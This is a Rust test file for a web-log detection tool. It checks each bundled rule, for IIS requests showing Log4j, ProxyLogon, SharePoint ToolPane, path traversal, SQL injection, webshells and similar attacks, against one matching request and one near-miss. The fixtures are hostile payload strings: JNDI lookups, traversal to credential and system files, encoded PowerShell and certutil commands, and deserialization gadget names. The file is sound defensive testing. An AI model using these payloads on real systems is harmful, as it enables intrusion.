//! Each bundled rule against a request it must report and one, differing in a
//! single respect, that it must not.

use std::sync::LazyLock;

use triage_sigma::{
    load, parse_documents, Event, FieldKey, FieldValue, Parsed, Rule, RuleOrigin, RuleSet,
    RuleSetOptions,
};

static RULES: LazyLock<RuleSet> =
    LazyLock::new(|| load(&RuleSetOptions::default()).expect("built-in rules load"));

/// A request as IIS logs it. An empty field is logged as `-`.
#[derive(Clone)]
struct TestEvent {
    method: &'static str,
    stem: &'static str,
    query: &'static str,
    user_agent: &'static str,
    cookie: &'static str,
    referer: &'static str,
    status: i64,
    /// Stem and query together, `cs-uri`.
    uri: String,
    line: String,
}

impl TestEvent {
    fn new(method: &'static str, query: &'static str) -> Self {
        TestEvent {
            method,
            stem: "/app/default.aspx",
            query,
            user_agent: "Mozilla/5.0",
            cookie: "",
            referer: "https://www.example.com/",
            status: 200,
            uri: String::new(),
            line: String::new(),
        }
        .logged()
    }

    fn get(query: &'static str) -> Self {
        Self::new("GET", query)
    }

    /// A request for a path, with no query.
    fn path(stem: &'static str) -> Self {
        Self::get("").stem(stem)
    }

    fn stem(mut self, stem: &'static str) -> Self {
        self.stem = stem;
        self.logged()
    }

    fn cookie(mut self, cookie: &'static str) -> Self {
        self.cookie = cookie;
        self.logged()
    }

    fn method(mut self, method: &'static str) -> Self {
        self.method = method;
        self.logged()
    }

    fn status(mut self, status: i64) -> Self {
        self.status = status;
        self.logged()
    }

    fn user_agent(mut self, user_agent: &'static str) -> Self {
        self.user_agent = user_agent;
        self.logged()
    }

    fn referer(mut self, referer: &'static str) -> Self {
        self.referer = referer;
        self.logged()
    }

    fn logged(mut self) -> Self {
        let dash = |value: &'static str| if value.is_empty() { "-" } else { value };
        self.uri = if self.query.is_empty() {
            self.stem.to_string()
        } else {
            format!("{}?{}", self.stem, self.query)
        };
        self.line = format!(
            "2026-01-02 03:04:05 192.0.2.10 {} {} {} 443 - 198.51.100.7 {} {} {} {} 0 0 15",
            self.method,
            self.stem,
            dash(self.query),
            dash(self.user_agent),
            dash(self.cookie),
            dash(self.referer),
            self.status,
        );
        self
    }
}

impl Event for TestEvent {
    fn field(&self, key: &FieldKey) -> Option<FieldValue<'_>> {
        let text = match key {
            FieldKey::CsMethod => self.method,
            FieldKey::CsUriStem => self.stem,
            FieldKey::CsUriQuery => self.query,
            FieldKey::CsUri => &self.uri,
            FieldKey::CsUserAgent => self.user_agent,
            FieldKey::CsCookie => self.cookie,
            FieldKey::CsReferer => self.referer,
            FieldKey::ScStatus => return Some(FieldValue::Int(self.status)),
            _ => return None,
        };
        (!text.is_empty()).then_some(FieldValue::Str(text))
    }

    fn raw_line(&self) -> &str {
        &self.line
    }
}

/// Whether the rule with this title reports the event.
fn fires(title: &str, event: &TestEvent) -> bool {
    assert!(
        RULES.rules().iter().any(|rule| rule.meta.title == title),
        "no rule is titled `{title}`"
    );
    RULES
        .evaluate(event)
        .any(|(rule, _)| rule.meta.title == title)
}

#[track_caller]
fn assert_fires(title: &str, event: &TestEvent) {
    assert!(fires(title, event), "`{title}` misses {}", event.line);
}

#[track_caller]
fn assert_silent(title: &str, event: &TestEvent) {
    assert!(!fires(title, event), "`{title}` reports {}", event.line);
}

const F5: &str = "F5 BIG-IP iControl Rest API Command Execution - Webserver";

#[test]
fn sigmahq_web_f5_tm_utility_bash_api_request_fires() {
    assert_fires(F5, &TestEvent::new("POST", "/mgmt/tm/util/bash"));
}

#[test]
fn sigmahq_web_f5_tm_utility_bash_api_request_near_miss() {
    assert_silent(F5, &TestEvent::get("/mgmt/tm/util/bash"));
    assert_silent(F5, &TestEvent::new("POST", "/mgmt/tm/util/bash/x"));
}

const SHORTNAME: &str = "Successful IIS Shortname Fuzzing Scan";

#[test]
fn sigmahq_web_iis_tilt_shortname_scan_fires() {
    assert_fires(SHORTNAME, &TestEvent::get("/*~1*/a.aspx"));
    let options = TestEvent::new("OPTIONS", "/*~1*/a.aspx").status(301);
    assert_fires(SHORTNAME, &options);
}

#[test]
fn sigmahq_web_iis_tilt_shortname_scan_near_miss() {
    assert_silent(SHORTNAME, &TestEvent::get("/*~1*/a.aspx").status(404));
    assert_silent(SHORTNAME, &TestEvent::get("/*~2*/a.aspx"));
}

const JAVA: &str = "Java Payload Strings";

#[test]
fn sigmahq_web_java_payload_in_access_logs_fires() {
    assert_fires(JAVA, &TestEvent::get("/%24%7B%28%23a%3D%40x"));
    assert_fires(JAVA, &TestEvent::get("x=getRuntime().exec('id')"));
}

#[test]
fn sigmahq_web_java_payload_in_access_logs_near_miss() {
    assert_silent(JAVA, &TestEvent::get("x=getRuntime().exit(0)"));
}

const JNDI: &str = "JNDIExploit Pattern";

#[test]
fn sigmahq_web_jndi_exploit_fires() {
    let event = TestEvent::get("x=ldap://192.0.2.1:1389/Basic/Command/Base64/aWQ=");
    assert_fires(JNDI, &event);
}

#[test]
fn sigmahq_web_jndi_exploit_near_miss() {
    let event = TestEvent::get("x=ldap://192.0.2.1:1389/Basic/Command/aWQ=");
    assert_silent(JNDI, &event);
}

const TRAVERSAL: &str = "Path Traversal Exploitation Attempts";

#[test]
fn sigmahq_web_path_traversal_exploitation_attempt_fires() {
    assert_fires(TRAVERSAL, &TestEvent::get("f=../../../etc/passwd"));
    assert_fires(TRAVERSAL, &TestEvent::get("f=%2e%2e/%2e%2e/%2e%2e/etc/x"));
}

#[test]
fn sigmahq_web_path_traversal_exploitation_attempt_near_miss() {
    assert_silent(TRAVERSAL, &TestEvent::get("f=../../etc/passwd"));
}

const SOURCE_CODE: &str = "Source Code Enumeration Detection by Keyword";

#[test]
fn sigmahq_web_source_code_enumeration_fires() {
    assert_fires(SOURCE_CODE, &TestEvent::get("f=/.git/config"));
}

#[test]
fn sigmahq_web_source_code_enumeration_near_miss() {
    assert_silent(SOURCE_CODE, &TestEvent::get("f=/.gitignore"));
}

const SQLI: &str = "SQL Injection Strings In URI";

#[test]
fn sigmahq_web_sql_injection_in_access_logs_fires() {
    assert_fires(SQLI, &TestEvent::get("id=1%20UNION%20SELECT%202"));
    // `\*` in the rule is a literal asterisk.
    assert_fires(SQLI, &TestEvent::get("q=1%20select%20*%20from%20t"));
}

#[test]
fn sigmahq_web_sql_injection_in_access_logs_near_miss() {
    let event = TestEvent::get("id=1%20UNION%20SELECT%202");
    assert_silent(SQLI, &event.clone().status(404));
    assert_silent(SQLI, &event.method("POST"));
    assert_silent(SQLI, &TestEvent::get("q=1%20select%20a%20from%20t"));
}

const SSTI: &str = "Server Side Template Injection Strings";

#[test]
fn sigmahq_web_ssti_in_access_logs_fires() {
    assert_fires(SSTI, &TestEvent::get("name={{7*7}}"));
}

#[test]
fn sigmahq_web_ssti_in_access_logs_near_miss() {
    assert_silent(SSTI, &TestEvent::get("name={{7*7}}").status(404));
    assert_silent(SSTI, &TestEvent::get("name={7*7}"));
}

const RECON: &str = "Suspicious User-Agents Related To Recon Tools";

#[test]
fn sigmahq_web_susp_useragents_fires() {
    let event = TestEvent::get("id=1").user_agent("sqlmap/1.8#stable+(https://sqlmap.org)");
    assert_fires(RECON, &event);
}

#[test]
fn sigmahq_web_susp_useragents_near_miss() {
    // The tool's name anywhere but in the user agent.
    assert_silent(RECON, &TestEvent::get("q=sqlmap/1.8"));
}

const WINDOWS_PATH: &str = "Suspicious Windows Strings In URI";

#[test]
fn sigmahq_web_susp_windows_path_uri_fires() {
    assert_fires(WINDOWS_PATH, &TestEvent::get("f=C:/Windows/win.ini"));
    assert_fires(WINDOWS_PATH, &TestEvent::get("f=C%3A%5CUsers%5Ca"));
}

#[test]
fn sigmahq_web_susp_windows_path_uri_near_miss() {
    assert_silent(WINDOWS_PATH, &TestEvent::get("f=D:/Windows/win.ini"));
}

const REGEORG: &str = "Webshell ReGeorg Detection Via Web Logs";

fn regeorg() -> TestEvent {
    TestEvent::new("POST", "cmd=connect&target=192.0.2.1&port=3389")
        .user_agent("")
        .referer("")
}

#[test]
fn sigmahq_web_webshell_regeorg_fires() {
    assert_fires(REGEORG, &regeorg());
}

#[test]
fn sigmahq_web_webshell_regeorg_near_miss() {
    assert_silent(REGEORG, &regeorg().user_agent("Mozilla/5.0"));
    assert_silent(REGEORG, &regeorg().referer("https://www.example.com/"));
    assert_silent(REGEORG, &regeorg().method("GET"));
}

const WEBSHELL: &str = "Windows Webshell Strings";

#[test]
fn sigmahq_web_win_webshells_in_access_logs_fires() {
    assert_fires(WEBSHELL, &TestEvent::get("c=whoami"));
    assert_fires(WEBSHELL, &TestEvent::get("c=cmd+/c+dir"));
}

#[test]
fn sigmahq_web_win_webshells_in_access_logs_near_miss() {
    assert_silent(WEBSHELL, &TestEvent::new("POST", "c=whoami"));
    assert_silent(WEBSHELL, &TestEvent::get("c=who"));
}

const XSS: &str = "Cross Site Scripting Strings";

#[test]
fn sigmahq_web_xss_in_access_logs_fires() {
    assert_fires(XSS, &TestEvent::get("q=<script>alert(1)</script>"));
    assert_fires(XSS, &TestEvent::get("q=%3Cscript%3Ealert(1)"));
}

#[test]
fn sigmahq_web_xss_in_access_logs_near_miss() {
    let event = TestEvent::get("q=<script>alert(1)</script>");
    assert_silent(XSS, &event.status(404));
    assert_silent(XSS, &TestEvent::get("q=script"));
}

const COMMAND: &str = "Command Execution In Query String";

#[test]
fn suite_web_command_execution_in_query_fires() {
    for query in [
        "x=cmd.exe",
        "x=cmd+/c+dir",
        "x=cmd%20/c%20dir",
        "run=a;powershell+-nop",
        "x=pwsh",
        "x=a+-enc+aQBkAA==",
        "x=a+-EncodedCommand+aQBkAA==",
        "x=1|whoami",
        "x=1%26certutil+-urlcache",
    ] {
        assert_fires(COMMAND, &TestEvent::new("POST", query));
    }
}

#[test]
fn suite_web_command_execution_in_query_near_miss() {
    for query in ["x=cmd", "x=cmd+/x+dir", "x=power+shell", "x=utf-8-encoded"] {
        assert_silent(COMMAND, &TestEvent::new("POST", query));
    }
    assert_silent(COMMAND, &TestEvent::path("/docs/whoami"));
}

const WEBSHELL_NAME: &str = "Known Webshell File Request";

const WEBSHELL_NOT_FOUND: &str = "Known Webshell File Requested But Not Found";

/// Every name both rules list, and pages under `/aspnet_client/`.
const WEBSHELL_STEMS: &[&str] = &[
    "/aspxspy.aspx",
    "/aspxspy2.aspx",
    "/cmd.asp",
    "/cmd.aspx",
    "/cmdasp.asp",
    "/cmdasp.aspx",
    "/cmdexec.aspx",
    "/filesystembrowser.aspx",
    "/ntdaddy.asp",
    "/remexp.asp",
    "/shell.asp",
    "/shell.aspx",
    "/spexec.aspx",
    "/spinstall.aspx",
    "/spinstall0.aspx",
    "/spinstall1.aspx",
    "/spinstall2.aspx",
    "/tunnel.aspx",
    "/webshell.asp",
    "/webshell.aspx",
    "/wso.aspx",
    "/zehir.asp",
    "/zehir4.asp",
    "/uploads/Shell.aspx",
    "/_layouts/15/spinstall0.aspx",
    "/aspnet_client/a1b2.asp",
    "/aspnet_client/system_web/a1b2.aspx",
    "/aspnet_client/a1b2.ashx",
    "/aspnet_client/a1b2.asmx",
];

const NOT_WEBSHELL_STEMS: &[&str] = &[
    "/uploads/nutshell.aspx",
    "/uploads/cmd.aspx.txt",
    "/aspnet_client/system_web/4_0_30319/WebUIValidation.js",
];

#[test]
fn suite_web_webshell_file_names_fires() {
    for stem in WEBSHELL_STEMS {
        assert_fires(WEBSHELL_NAME, &TestEvent::path(stem));
        assert_fires(WEBSHELL_NAME, &TestEvent::path(stem).status(500));
    }
}

#[test]
fn suite_web_webshell_file_names_near_miss() {
    for stem in NOT_WEBSHELL_STEMS {
        assert_silent(WEBSHELL_NAME, &TestEvent::path(stem));
    }
    // The other rule's.
    let missing = TestEvent::path("/uploads/cmd.aspx").status(404);
    assert_silent(WEBSHELL_NAME, &missing);
}

#[test]
fn suite_web_webshell_file_names_not_found_fires() {
    for stem in WEBSHELL_STEMS {
        assert_fires(WEBSHELL_NOT_FOUND, &TestEvent::path(stem).status(404));
    }
}

#[test]
fn suite_web_webshell_file_names_not_found_near_miss() {
    for stem in NOT_WEBSHELL_STEMS {
        assert_silent(WEBSHELL_NOT_FOUND, &TestEvent::path(stem).status(404));
    }
    // The other rule's.
    let found = TestEvent::path("/uploads/cmd.aspx");
    assert_silent(WEBSHELL_NOT_FOUND, &found);
}

/// The one rule in a bundled file's text.
fn parse_rule(text: &str) -> Rule {
    let mut parsed = parse_documents(text, RuleOrigin::BuiltinSuite, "test");
    assert_eq!(parsed.len(), 1);
    match parsed.remove(0) {
        Ok(Parsed::Rule(rule)) => rule,
        other => panic!("expected a rule, got {other:?}"),
    }
}

/// Sigma cannot share a list between rules, so the two files each hold a copy.
#[test]
fn suite_web_webshell_file_names_rules_list_the_same_files() {
    let found = parse_rule(include_str!("../rules/suite/web_webshell_file_names.yml"));
    let not_found = parse_rule(include_str!(
        "../rules/suite/web_webshell_file_names_not_found.yml"
    ));
    for selection in ["selection_name", "selection_aspnet_client"] {
        let listed = found.detection.get(selection);
        assert!(listed.is_some(), "no `{selection}`");
        assert_eq!(listed, not_found.detection.get(selection), "{selection}");
    }
}

const WEBSHELL_PARAMETER: &str = "Webshell Command Parameter";

#[test]
fn suite_web_webshell_parameters_fires() {
    assert_fires(WEBSHELL_PARAMETER, &TestEvent::get("cmd=dir"));
    assert_fires(WEBSHELL_PARAMETER, &TestEvent::get("a=1&exec=dir"));
    let php = TestEvent::get("cmd=dir").stem("/index.php");
    assert_fires(WEBSHELL_PARAMETER, &php);
    let handler = TestEvent::get("exec=dir").stem("/handler");
    assert_fires(WEBSHELL_PARAMETER, &handler);
}

#[test]
fn suite_web_webshell_parameters_near_miss() {
    assert_silent(WEBSHELL_PARAMETER, &TestEvent::get("subcmd=dir"));
    assert_silent(WEBSHELL_PARAMETER, &TestEvent::get("a=1&execute_on=dir"));
}

const SENSITIVE_FILE: &str = "Sensitive File Served";

#[test]
fn suite_web_sensitive_file_access_fires() {
    for stem in [
        "/web.config",
        "/app/Web.config",
        "/.env",
        "/.git/HEAD",
        "/appsettings.json",
        "/global.asax",
        "/x/machine.config",
    ] {
        assert_fires(SENSITIVE_FILE, &TestEvent::path(stem));
    }
    assert_fires(SENSITIVE_FILE, &TestEvent::get("file=..%5Cweb.config"));
    assert_fires(SENSITIVE_FILE, &TestEvent::get("file=/srv/.env"));
}

#[test]
fn suite_web_sensitive_file_access_near_miss() {
    for stem in ["/web.config", "/.env", "/.git/HEAD"] {
        assert_silent(SENSITIVE_FILE, &TestEvent::path(stem).status(404));
    }
    for stem in ["/web.configuration", "/.environment", "/.gitignore"] {
        assert_silent(SENSITIVE_FILE, &TestEvent::path(stem));
    }
}

const VIEWSTATE: &str = "ViewState Deserialization Payload In Query String";

#[test]
fn suite_web_viewstate_deserialization_fires() {
    for query in [
        "__VIEWSTATE=ysoserial",
        "__VIEWSTATE=TypeConfuseDelegate",
        "a=1&__VIEWSTATE=ObjectDataProvider",
        // `ObjectDataProvider`, then `TextFormattingRunProperties`, in the
        // middle of base64 data, at each of the three ways it can align.
        "__VIEWSTATE=/wEHT2JqZWN0RGF0YVByb3ZpZGVyEgY=",
        "__VIEWSTATE=/wEHB09iamVjdERhdGFQcm92aWRlchIG",
        "__VIEWSTATE=%2FwEHBwdPYmplY3REYXRhUHJvdmlkZXISBg%3D%3D",
        "__VIEWSTATE=/wEHVGV4dEZvcm1hdHRpbmdSdW5Qcm9wZXJ0aWVzEgY=",
        "__VIEWSTATE=/wEHB1RleHRGb3JtYXR0aW5nUnVuUHJvcGVydGllcxIG",
        "__VIEWSTATE=/wEHBwdUZXh0Rm9ybWF0dGluZ1J1blByb3BlcnRpZXMSBg==",
    ] {
        assert_fires(VIEWSTATE, &TestEvent::get(query));
    }
}

#[test]
fn suite_web_viewstate_deserialization_near_miss() {
    for query in [
        "__VIEWSTATE=/wEPDwUKLTEwMDAwMDAwMA9kZA==",
        "q=ObjectDataProvider",
        // Base64 in another case is other data.
        "__VIEWSTATE=/wEHt2jQzwn0rgf0yvbYb3zPzgvYEgY=",
    ] {
        assert_silent(VIEWSTATE, &TestEvent::get(query));
    }
}

const PROXYSHELL: &str = "Exchange Autodiscover Path Confusion";
const AUTODISCOVER: &str = "/autodiscover/autodiscover.json";

#[test]
fn suite_web_exchange_autodiscover_ssrf_fires() {
    for query in [
        "@example.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@example.com",
        "a=a@example.com/powershell/?X-Rps-CAT=AAAA",
        "a=a%40example.com/ews/exchange.asmx",
        "@example.com",
    ] {
        assert_fires(PROXYSHELL, &TestEvent::get(query).stem(AUTODISCOVER));
    }
}

#[test]
fn suite_web_exchange_autodiscover_ssrf_near_miss() {
    // What Outlook asks for.
    for query in [
        "Email=user@example.com&Protocol=ActiveSync",
        "Email=user%40example.com&Protocol=Ews&RedirectCount=1",
    ] {
        assert_silent(PROXYSHELL, &TestEvent::get(query).stem(AUTODISCOVER));
    }
    let query = "@example.com/mapi/nspi/";
    assert_silent(PROXYSHELL, &TestEvent::get(query).stem("/a.json"));
    let query = "example.com/mapi/nspi/";
    assert_silent(PROXYSHELL, &TestEvent::get(query).stem(AUTODISCOVER));
}

const PROXYLOGON: &str = "Exchange ProxyLogon Request";

#[test]
fn suite_web_exchange_proxylogon_fires() {
    assert_fires(PROXYLOGON, &TestEvent::path("/owa/auth/x.js"));
    assert_fires(PROXYLOGON, &TestEvent::path("/ecp/y.js").method("POST"));
    let cookie = "X-BEResource=a]@example.com:444/ecp/proxyLogon.ecp?#~1941997017";
    let event = TestEvent::path("/ecp/default.flt").cookie(cookie);
    assert_fires(PROXYLOGON, &event);
    let cookie = "X-AnonResource=true;+X-AnonResource-Backend=example.com/ecp/default.flt?~3";
    let event = TestEvent::path("/owa/auth/x.css").cookie(cookie);
    assert_fires(PROXYLOGON, &event);
}

#[test]
fn suite_web_exchange_proxylogon_near_miss() {
    // The scripts Exchange itself serves are under its version number.
    for stem in [
        "/owa/auth/15.1.2106/scripts/premium/flogon.js",
        "/ecp/15.1.2106.2/scripts/js.js",
        "/owa/auth/x.json",
    ] {
        assert_silent(PROXYLOGON, &TestEvent::path(stem));
    }
    let event = TestEvent::path("/ecp/default.flt").cookie("X-BackEndCookie=a");
    assert_silent(PROXYLOGON, &event);
    let event = TestEvent::path("/app/a.flt").cookie("X-BEResource=a~1");
    assert_silent(PROXYLOGON, &event);
}

const TOOLSHELL: &str = "SharePoint ToolPane Exploitation Attempt";

#[test]
fn suite_web_sharepoint_toolpane_fires() {
    let event = TestEvent::new("POST", "DisplayMode=Edit&a=/ToolPane.aspx");
    for stem in [
        "/_layouts/15/ToolPane.aspx",
        "/_layouts/16/ToolPane.aspx",
        "/sites/a/_layouts/15/ToolPane.aspx/",
    ] {
        assert_fires(TOOLSHELL, &event.clone().stem(stem));
    }
}

#[test]
fn suite_web_sharepoint_toolpane_near_miss() {
    let toolpane = "/_layouts/15/ToolPane.aspx";
    let event = TestEvent::new("POST", "DisplayMode=View").stem(toolpane);
    assert_silent(TOOLSHELL, &event);
    let event = TestEvent::new("POST", "DisplayMode=Edit").stem("/_layouts/15/start.aspx");
    assert_silent(TOOLSHELL, &event);
}

const NEMESIIS: &str = "NemesIIS ASP.NET Code Injection Attempt";

#[test]
fn suite_web_nemesiis_fires() {
    // Synthetic: the published shape, without a working payload.
    for stem in [
        "/:\u{201d},1)\u{2028}x/default.aspx",
        "/:\u{ff02},1)\u{2028}x/default.aspx",
        "/:%E2%80%9D,1)%E2%80%A8x/default.aspx",
        "/a\u{2028}#If+P=0/default.aspx",
    ] {
        assert_fires(NEMESIIS, &TestEvent::path(stem));
    }
    // The separator in the path and the directive in the query.
    let split = TestEvent::get("a=#If+P=0").stem("/a\u{2028}x/default.aspx");
    assert_fires(NEMESIIS, &split);
}

#[test]
fn suite_web_nemesiis_near_miss() {
    for stem in [
        // One half of the shape alone.
        "/:\u{201d},1)x/default.aspx",
        "/a\u{2028}x/default.aspx",
        "/a#If+P=0/default.aspx",
        // How IISTriage writes the separator, which is not how IIS logs it.
        "/:\u{201d},1)<U+2028>x/default.aspx",
    ] {
        assert_silent(NEMESIIS, &TestEvent::path(stem));
    }
}

const LOG4SHELL: &str = "Log4j JNDI Lookup String";

#[test]
fn suite_web_log4j_jndi_lookup_fires() {
    let lookup = "${jndi:ldap://192.0.2.1/a}";
    assert_fires(LOG4SHELL, &TestEvent::get(lookup));
    assert_fires(LOG4SHELL, &TestEvent::get("").user_agent(lookup));
    assert_fires(LOG4SHELL, &TestEvent::get("x=%24%7Bjndi%3Adns%3A//a%7D"));
    assert_fires(LOG4SHELL, &TestEvent::get("x=${${lower:j}ndi:ldap://a}"));
    assert_fires(LOG4SHELL, &TestEvent::get("x=${${::-j}ndi:ldap://a}"));
    // The gap this rule fills.
    assert_silent(JNDI, &TestEvent::get(lookup));
}

#[test]
fn suite_web_log4j_jndi_lookup_near_miss() {
    assert_silent(LOG4SHELL, &TestEvent::get("x={jndi:ldap://a}"));
    assert_silent(LOG4SHELL, &TestEvent::get("x=${name}"));
}

const SPRING4SHELL: &str = "Spring4Shell Class Loader Parameter";

#[test]
fn suite_web_spring4shell_fires() {
    for query in [
        "class.module.classLoader.resources.context.parent.pipeline.first.prefix=x",
        "class%2Emodule%2EclassLoader%2Eresources=x",
    ] {
        assert_fires(SPRING4SHELL, &TestEvent::get(query));
    }
}

#[test]
fn suite_web_spring4shell_near_miss() {
    assert_silent(SPRING4SHELL, &TestEvent::get("class.module.name=x"));
}

const F5_STEM: &str = "F5 BIG-IP iControl Rest API Command Execution - URI Stem";

#[test]
fn suite_web_f5_tm_utility_bash_stem_fires() {
    let event = TestEvent::path("/mgmt/tm/util/bash").method("POST");
    assert_fires(F5_STEM, &event);
    // The gap this rule fills.
    assert_silent(F5, &event);
}

#[test]
fn suite_web_f5_tm_utility_bash_stem_near_miss() {
    assert_silent(F5_STEM, &TestEvent::path("/mgmt/tm/util/bash"));
    let event = TestEvent::path("/mgmt/tm/util/bash/x").method("POST");
    assert_silent(F5_STEM, &event);
}

const SHORTNAME_STEM: &str = "IIS Shortname Scan - URI Stem";

#[test]
fn suite_web_iis_shortname_scan_stem_fires() {
    for (stem, status) in [
        ("/*~1*/a.aspx", 404),
        ("/a*~1*/.aspx", 400),
        ("/a%2A~1%2A/.aspx", 404),
    ] {
        let event = TestEvent::path(stem).status(status);
        assert_fires(SHORTNAME_STEM, &event);
        // The gap this rule fills.
        assert_silent(SHORTNAME, &event);
    }
}

#[test]
fn suite_web_iis_shortname_scan_stem_near_miss() {
    // The asterisk in the rule is a literal one.
    assert_silent(SHORTNAME_STEM, &TestEvent::path("/PROGRA~1/a.aspx"));
    assert_silent(SHORTNAME_STEM, &TestEvent::path("/*/a.aspx"));
}

const TRAVERSAL_STEM: &str = "Path Traversal - URI Stem";

#[test]
fn suite_web_path_traversal_stem_fires() {
    for stem in [
        "/a/../../windows/win.ini",
        r"/a/..\..\windows\win.ini",
        "/a/%2e%2e/%2e%2e/windows/win.ini",
        "/a/..%5c..%5cwindows/win.ini",
        "/a/..%255c..%255cwindows/win.ini",
        "/a/%252e%252e%252fwindows/win.ini",
        "/a/..%c0%af..%c0%afwindows/win.ini",
    ] {
        let event = TestEvent::path(stem);
        assert_fires(TRAVERSAL_STEM, &event);
        // The gap this rule fills.
        assert_silent(TRAVERSAL, &event);
    }
}

#[test]
fn suite_web_path_traversal_stem_near_miss() {
    for stem in ["/a/../b.aspx", "/a/.../.../b.aspx", "/a/b..c/d.aspx"] {
        assert_silent(TRAVERSAL_STEM, &TestEvent::path(stem));
    }
}
